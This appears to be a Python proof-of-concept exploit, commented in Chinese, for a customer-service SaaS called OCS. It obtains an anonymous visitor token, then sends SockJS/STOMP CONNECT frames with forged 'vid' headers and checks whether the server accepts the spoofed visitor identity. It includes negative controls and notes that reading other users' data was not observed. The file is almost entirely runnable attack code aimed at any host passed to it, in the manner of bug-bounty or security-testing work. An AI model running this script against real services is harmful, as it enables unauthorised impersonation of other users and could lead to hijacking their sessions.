#!/usr/bin/env python3
# OCS 客服 SaaS：SockJS/STOMP CONNECT 的 vid 头未被服务端校验 -> principal 可自选
# 用法: python3 ocs_stomp_vid_unbound.py https://<ocs-host> <公开访客key> [Origin]
# 依赖: pip install websocket-client
#
# 判据: 唯一变量改为自造 vid 后，CONNECTED 帧的 user-name 原样变成 <cid>_<自造vid>
#
# 协议要点（踩过的坑，照抄即可）:
#  - 握手: GET {base}/api/v1/v/ws/{3位数字}/{8位随机}/websocket, Upgrade: websocket
#  - 服务端首帧 "o"（SockJS open）
#  - 发送侧必须 JSON 数组包裹: ws.send(json.dumps([frame]))，NUL 由 json 转义为 \u0000
#  - 帧尾必须带 NUL（python 里写 "\x00" 或 "\u0000"）
#  - 裸发文本帧 => 服务端 c[1007,""] 断连；帧格式偏差 => ERROR "CONNECT shouldn't have a payload"
#  - /api/v1/v/ws/info 偶发 20s 超时，不能据此判"无 WS"；用 /websocket 回 101 判活
#  - SockJS 形态 /api/v1/v/ws/{3位}/{8位}/info 单独打 404/0B，同样不能当"无 WS"证据

import sys, json, ssl, time, random, string, urllib.request

TARGET = sys.argv[1].rstrip('/')                    # https://<ocs-host>
KEY    = sys.argv[2]                                # 公开访客 key = 前端 URL 里的 key
ORIGIN = sys.argv[3] if len(sys.argv) > 3 else 'https://' + TARGET.split('//', 1)[1]

ctx = ssl._create_unverified_context()
UA  = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0'


def _req(path, data=None, headers=None):
    h = {'User-Agent': UA, 'Origin': ORIGIN}
    h.update(headers or {})
    body = None if data is None else json.dumps(data).encode()
    if body is not None:
        h['Content-Type'] = 'application/json'
    return urllib.request.urlopen(urllib.request.Request(TARGET + path, data=body, headers=h), context=ctx, timeout=15).read()


# 0) 端点判活
info = json.loads(_req('/api/v1/v/ws/info'))
assert info.get('websocket') is True, info
print('[info ]', info)

# 1) 零凭据换匿名访客会话
d = json.loads(_req('/api/v1/v/init?key=' + KEY, {'cid': KEY}))['data']
cid, real_vid, tk = str(d['cp']['id']), str(d['vid']), d['tk']
print('[init ] cid=%s vid=%s tk=%s...' % (cid, real_vid, tk[:8]))

import websocket


def connect(vid_header, token=None, cid_header=None):
    """建 SockJS 连接并发一帧 CONNECT，返回 (ws, 首个回帧文本)"""
    url = TARGET.replace('https', 'wss') + '/api/v1/v/ws/%d/%s/websocket' % (
        random.randint(100, 999), ''.join(random.choices(string.ascii_lowercase, k=8)))
    ws = websocket.create_connection(
        url, timeout=10,
        sslopt={'cert_reqs': ssl.CERT_NONE, 'check_hostname': False},
        header=['Origin: ' + ORIGIN, 'User-Agent: ' + UA],
        suppress_origin=True)
    assert ws.recv() == 'o', 'SockJS open frame 未到'
    frame = ('CONNECT\nx-v-token:%s\ncid:%s\nvid:%s\naid:null\n'
             'accept-version:1.1,1.0\nheart-beat:5000,5000\n\n' % (
                 token if token is not None else tk,
                 cid_header if cid_header is not None else cid,
                 vid_header)) + '\x00'
    ws.send(json.dumps([frame]))
    try:
        return ws, ws.recv()
    except Exception as e:                    # 静默拒绝时这里就是 timeout
        return ws, '<no frame: %s>' % e


# 2) 基线：自家真实 vid
ws, r = connect(real_vid);        print('[base ]', r[:160]); ws.close(); time.sleep(2)

# 3) 单变量：换自造 vid（不存在的大数 / 极小值 / 非数字串）
for forged in ('829230965430816799', '1', 'qa-probe-%d' % int(time.time())):
    ws, r = connect(forged)
    print('[forge] vid=%-22s -> %s' % (forged, r[:160]))
    ws.close(); time.sleep(2)

# 4) 阴性对照（证明不是整体无鉴权，必须做）
for label, kw in (('cid 换别的租户', {'cid_header': '1309'}),
                  ('x-v-token 换垃圾', {'token': 'deadbeef' * 4})):
    ws, r = connect(real_vid, **kw)
    print('[ctrl ] %-14s -> %s' % (label, r[:160]))
    ws.close(); time.sleep(2)

# 5) 只读订阅观测（不发送任何 SEND）：
#    SUBSCRIBE /user/topic/visitor/receive（自家 vid 与自造 vid 各一次）
#    本轮实测：两档均无 RECEIPT、无消息、7s 超时（服务端不支持 receipt 且窗口内无推送）
#    => "实际读到他人会话内容"未观测到，结论止步于身份断言层，不要写成数据读取

print('\n判读：只有第 3 步的 vid 变了而 cid/token 没变却被接受，且 user-name 原样跟随 vid，'
      '即证明 vid 维未被服务端校验；第 4 步必须静默超时，否则是"整体无鉴权"而非本条缺陷。')